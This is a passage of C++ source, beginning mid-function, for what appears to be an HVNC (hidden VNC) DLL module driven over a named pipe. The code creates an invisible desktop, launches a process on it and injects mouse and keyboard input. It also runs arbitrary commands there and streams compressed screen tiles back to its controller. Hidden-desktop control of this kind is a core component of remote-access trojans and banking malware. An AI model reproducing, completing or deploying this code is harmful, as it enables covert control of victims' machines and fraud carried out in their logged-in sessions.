    int vk = kp->vkCode;
    if (!kp->unicodeChar.empty() && vk == 0)
        vk = VkKeyScanW(static_cast<wchar_t>(kp->unicodeChar[0])) & 0xFF;

    if (!kp->unicodeChar.empty() && kp->modifiers == 0) {
        /* Plain character → WM_CHAR */
        for (char c : kp->unicodeChar)
            PostMessageW(hwnd, WM_CHAR_MSG, static_cast<WPARAM>(c), 0);
    } else {
        /* Clipboard/edit shortcuts */
        if (hasCtrl && !hasShift && !hasAlt && !hasWin) {
            switch (vk) {
            case 0x43: SendMessageW(hwnd, WM_COPY_MSG,  0, 0); break;
            case 0x56: SendMessageW(hwnd, WM_PASTE_MSG, 0, 0); break;
            case 0x58: SendMessageW(hwnd, WM_CUT_MSG,   0, 0); break;
            case 0x5A: SendMessageW(hwnd, WM_UNDO_MSG,  0, 0); break;
            case 0x41: SendMessageW(hwnd, EM_SETSEL_MSG, 0, (LPARAM)-1); break;
            default: break;
            }
        }

        /* SetKeyboardState + PostMessage approach */
        BYTE keyState[256];
        GetKeyboardState(keyState);
        if (hasCtrl)  keyState[0x11] = 0x80;
        if (hasShift) keyState[0x10] = 0x80;
        if (hasAlt)   keyState[0x12] = 0x80;
        SetKeyboardState(keyState);

        UINT sc = MapVirtualKeyW(vk, 0);
        LPARAM downLP = (LPARAM)(1 | (sc << 16));
        LPARAM upLP   = (LPARAM)(1 | (sc << 16) | (1 << 30) | (1 << 31));

        if (kp->action == "down" || kp->action == "press")
            PostMessageW(hwnd, WM_KEYDOWN_MSG, vk, downLP);
        if (kp->action == "up" || kp->action == "press")
            PostMessageW(hwnd, WM_KEYUP_MSG, vk, upLP);

        Sleep(100);

        if (hasCtrl)  keyState[0x11] = 0;
        if (hasShift) keyState[0x10] = 0;
        if (hasAlt)   keyState[0x12] = 0;
        SetKeyboardState(keyState);
    }

    if (attached) AttachThreadInput(myTid, targetTid, FALSE);
    return 0;
}

/* ── Cleanup ─────────────────────────────────────────────────────────── */

struct PidCollector { std::vector<DWORD> pids; };
static BOOL CALLBACK pidCollectCb(HWND hw, LPARAM lp) {
    DWORD pid = 0;
    GetWindowThreadProcessId(hw, &pid);
    if (pid) {
        PidCollector* pc = reinterpret_cast<PidCollector*>(lp);
        bool found = false;
        for (size_t i = 0; i < pc->pids.size(); ++i)
            if (pc->pids[i] == pid) { found = true; break; }
        if (!found) pc->pids.push_back(pid);
    }
    return TRUE;
}

void cleanupDesktop(HvncSession& session) {
    if (!session.hDesktop) return;

    PidCollector pc;
    EnumDesktopWindows(session.hDesktop, pidCollectCb,
                       reinterpret_cast<LPARAM>(&pc));
    if (session.explorerPid) {
        bool found = false;
        for (size_t i = 0; i < pc.pids.size(); ++i)
            if (pc.pids[i] == session.explorerPid) { found = true; break; }
        if (!found) pc.pids.push_back(session.explorerPid);
    }
    for (size_t i = 0; i < pc.pids.size(); ++i) {
        HANDLE h = OpenProcess(PROCESS_TERMINATE_V, FALSE, pc.pids[i]);
        if (h) { TerminateProcess(h, 0); CloseHandle(h); }
    }
    CloseDesktop(session.hDesktop);
    session.hDesktop = NULL;
}

} /* anonymous namespace */

/* ══════════════════════════════════════════════════════════════════════
 * DLL entry point
 * ══════════════════════════════════════════════════════════════════════ */

static DWORD WINAPI mouseThreadProcOwned(LPVOID param) {
    DWORD ret = mouseThreadProc(param);
    delete reinterpret_cast<MouseParams*>(param);
    return ret;
}

static DWORD WINAPI keyThreadProcOwned(LPVOID param) {
    DWORD ret = keyThreadProc(param);
    delete reinterpret_cast<KeyParams*>(param);
    return ret;
}

extern "C" __declspec(dllexport) void __cdecl start(const char* pipeName) {
    try {
        if (!pipeName || !*pipeName) return;

        HvncSession session;
        session.hOrigDesktop = GetThreadDesktop(GetCurrentThreadId());

        /* Pipe update callback — receives mouse/keyboard/launch JSON */
        auto updateCallback = [&session](const std::vector<uint8_t>& data) {
            if (session.stopped.load()) return;
            std::string json(data.begin(), data.end());
            std::string type = jsonStr(json, "type");

            if (type == "mouse") {
                MouseParams* mp = new MouseParams();
                mp->hDesktop = session.hDesktop;
                mp->x = jsonInt(json, "x");
                mp->y = jsonInt(json, "y");
                mp->button = jsonStr(json, "button");
                if (mp->button.empty()) mp->button = "left";
                mp->action = jsonStr(json, "action");
                if (mp->action.empty()) mp->action = "click";
                mp->scrollDelta = jsonInt(json, "scroll_delta");
                mp->sx = jsonInt(json, "sx");
                mp->sy = jsonInt(json, "sy");
                mp->lastClickedHwnd = &session.lastClickedHwnd;
                mp->forcedFullFrames = &session.forcedFullFrames;
                HANDLE hThread = CreateThread(NULL, 0, mouseThreadProcOwned, mp, 0, NULL);
                if (hThread) CloseHandle(hThread);
                else delete mp;
            } else if (type == "key") {
                KeyParams* kp = new KeyParams();
                kp->hDesktop = session.hDesktop;
                kp->vkCode = jsonInt(json, "vk_code");
                kp->modifiers = jsonInt(json, "modifiers");
                kp->action = jsonStr(json, "action");
                if (kp->action.empty()) kp->action = "press";
                kp->unicodeChar = jsonStr(json, "char");
                kp->desktopName = session.desktopName;
                kp->lastClickedHwnd = &session.lastClickedHwnd;
                HANDLE hThread = CreateThread(NULL, 0, keyThreadProcOwned, kp, 0, NULL);
                if (hThread) CloseHandle(hThread);
                else delete kp;
            } else if (type == "launch") {
                std::string cmd = jsonStr(json, "cmd");
                if (!cmd.empty())
                    launchOnDesktop(cmd, session.desktopName);
            }
        };

        auto stopCallback = [&session]() {
            session.stopped.store(true);
        };

        auto options = ExecUnitUtils::CommunicationNamedPipesOptions::structuredCommand();
        options.maxInboundFrameBytes = 64u * 1024u * 1024u;
        ExecUnitUtils::CommunicationNamedPipesCommand pipe(
            pipeName, updateCallback, stopCallback, options);

        bool success = false;
        try {
            /* Connect and parse configuration */
            std::vector<uint8_t> configBytes;
            if (!pipe.TryConnect(configBytes)) return;

            HvncConfig config;
            if (!parseConfig(configBytes, config)) {
                const std::string msg = "Invalid HVNC configuration payload.";
                pipe.sendError(std::vector<uint8_t>(msg.begin(), msg.end()));
                pipe.sendReturnFailed();
                return;
            }
            session.tileSize = config.tileSize;

            /* Create hidden desktop */
            srand(static_cast<unsigned>(time(NULL)) ^ GetCurrentProcessId());
            std::string deskName = "HVNC_" + std::to_string(rand() % 100000);
            session.desktopName = deskName;

            int deskWLen = MultiByteToWideChar(CP_UTF8, 0, deskName.c_str(), -1, NULL, 0);
            std::vector<wchar_t> deskW(deskWLen);
            MultiByteToWideChar(CP_UTF8, 0, deskName.c_str(), -1, &deskW[0], deskWLen);

            session.hDesktop = CreateDesktopW(
                &deskW[0], NULL, NULL, 0, GENERIC_ALL, NULL);
            if (!session.hDesktop) {
                const std::string msg = "Failed to create hidden desktop.";
                pipe.sendError(std::vector<uint8_t>(msg.begin(), msg.end()));
                pipe.sendReturnFailed();
                return;
            }

            /* Launch configured process */
            STARTUPINFOW si;
            PROCESS_INFORMATION pi;
            ZeroMemory(&si, sizeof(si));
            ZeroMemory(&pi, sizeof(pi));
            si.cb = sizeof(si);
            si.lpDesktop = &deskW[0];

            int cmdWLen = MultiByteToWideChar(CP_UTF8, 0, config.process.c_str(), -1, NULL, 0);
            std::vector<wchar_t> cmdW(cmdWLen);
            MultiByteToWideChar(CP_UTF8, 0, config.process.c_str(), -1, &cmdW[0], cmdWLen);

            if (CreateProcessW(NULL, &cmdW[0], NULL, NULL, FALSE, 0,
                               NULL, NULL, &si, &pi)) {
                session.explorerPid = pi.dwProcessId;
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
            }

            /* Send status */
            std::string statusJson = "{\"t\":\"status\",\"msg\":\"Hidden desktop created: "
                                     + jsonEscape(deskName) + "\"}";
            pipe.sendResult(std::vector<uint8_t>(statusJson.begin(), statusJson.end()));

            /* Enable ongoing results and cooperative stop */
            pipe.sendConf_ongoingResult();
            pipe.sendConf_stoppable(30000);

            /* Give the process time to initialize its windows */
            Sleep(3000);

            /* ── Capture loop ──────────────────────────────────────── */
            int ts = session.tileSize;
            session.lastFullAt = GetTickCount();

            while (!session.stopped.load()) {
                CaptureResult cap = captureDesktop(session.hDesktop);
                if (!cap.ok || cap.pixels.empty()) {
                    Sleep(200);
                    continue;
                }

                int w = cap.width;
                int h = cap.height;
                DWORD now = GetTickCount();
                bool isFullFrame = session.prevPixels.empty() ||
                                   session.prevWidth != w ||
                                   session.prevHeight != h ||
                                   (now - session.lastFullAt) >= 5000 ||
                                   session.forcedFullFrames > 0;
                if (session.forcedFullFrames > 0) session.forcedFullFrames--;
                int tilesX = (w + ts - 1) / ts;
                int tilesY = (h + ts - 1) / ts;

                /* Build tile array */
                std::string tilesJson;
                tilesJson.reserve(32768);
                tilesJson += "[";
                int totalCompressed = 0;
                bool firstTile = true;

                for (int ty = 0; ty < tilesY && totalCompressed < MAX_FRAME_BYTES; ++ty) {
                    for (int tx = 0; tx < tilesX && totalCompressed < MAX_FRAME_BYTES; ++tx) {
                        int tileX = tx * ts;
                        int tileY = ty * ts;
                        int tileW = std::min(ts, w - tileX);
                        int tileH = std::min(ts, h - tileY);

                        bool changed = isFullFrame;
                        if (!changed) {
                            for (int row = 0; row < tileH; ++row) {
                                size_t off = ((size_t)(tileY + row) * w + tileX) * 4;
                                size_t rowBytes = (size_t)tileW * 4;
                                if (memcmp(&cap.pixels[off],
                                           &session.prevPixels[off], rowBytes) != 0) {
                                    changed = true;
                                    break;
                                }
                            }
                        }
                        if (!changed) continue;

                        /* Extract BGRA tile data */
                        std::vector<uint8_t> tileData(tileW * tileH * 4);
                        int pos = 0;
                        for (int row = 0; row < tileH; ++row) {
                            size_t off = ((size_t)(tileY + row) * w + tileX) * 4;
                            memcpy(&tileData[pos], &cap.pixels[off], tileW * 4);
                            pos += tileW * 4;
                        }

                        /* Compress and base64 encode */
                        std::vector<uint8_t> compressed = zlibStore(tileData.data(), tileData.size());
                        std::string encoded = base64Encode(compressed.data(), compressed.size());
                        totalCompressed += (int)encoded.size();

                        if (!firstTile) tilesJson += ",";
                        firstTile = false;

                        char tileBuf[128];
                        snprintf(tileBuf, sizeof(tileBuf),
                                 "{\"x\":%d,\"y\":%d,\"w\":%d,\"h\":%d,\"d\":\"",
                                 tileX, tileY, tileW, tileH);
                        tilesJson += tileBuf;
                        tilesJson += encoded;
                        tilesJson += "\"}";
                    }
                }
                tilesJson += "]";

                /* Update prev pixels for sent tiles only */
                if (session.prevPixels.size() != cap.pixels.size() ||
                    session.prevWidth != w || session.prevHeight != h) {
                    session.prevPixels.resize(cap.pixels.size());
                }
                /* Copy the full frame into prev (for simplicity; tiles that
                   exceeded MAX_FRAME_BYTES will be re-detected next frame) */
                if (!firstTile) { /* at least one tile was sent */
                    memcpy(session.prevPixels.data(), cap.pixels.data(), cap.pixels.size());
                }
                session.prevWidth = w;
                session.prevHeight = h;
                session.frameCount++;
                if (isFullFrame) session.lastFullAt = GetTickCount();

                if (firstTile) { /* no tiles changed */
                    Sleep(100);
                    continue;
                }

                /* Build frame JSON */
                std::string frameJson = "{\"t\":\"";
                frameJson += isFullFrame ? "full" : "diff";
                frameJson += "\",\"w\":";
                frameJson += std::to_string(w);
                frameJson += ",\"h\":";
                frameJson += std::to_string(h);
                frameJson += ",\"tiles\":";
                frameJson += tilesJson;
                frameJson += "}";

                if (!pipe.sendResult(std::vector<uint8_t>(frameJson.begin(), frameJson.end()))) {
                    break; /* pipe broken */
                }

                Sleep(300); /* ~3 fps — fast enough for interaction, slow enough for delivery */
            }

            success = true;
        } catch (...) {
            /* Operation failure — still attempt completion */
        }

        /* Cleanup hidden desktop */
        cleanupDesktop(session);

        /* Terminal completion */
        if (success)
            pipe.sendReturnSuccess();
        else
            pipe.sendReturnFailed();

    } catch (...) {
        /* No C++ exception may escape the DLL entry point */
    }
}
